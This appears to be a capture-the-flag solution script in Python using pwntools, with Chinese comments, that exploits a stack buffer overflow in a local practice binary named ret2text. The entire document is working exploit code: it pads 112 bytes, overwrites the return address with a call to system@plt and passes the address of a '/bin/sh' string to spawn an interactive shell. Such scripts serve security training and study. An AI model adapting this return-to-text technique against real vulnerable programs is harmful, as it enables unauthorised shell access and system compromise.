from pwn import *

p = process('./ret2text')
p.recvuntil(b'do you know anything?\n')

offset = 112                  # 填充长度，覆盖到返回地址
target_call = 0x08048641      # 跳转地址：call <system@plt>
binsh_addr = 0x08048763       # "/bin/sh" 字符串地址

payload = b'A' * offset + p32(target_call) + p32(binsh_addr)

p.sendline(payload)
p.interactive()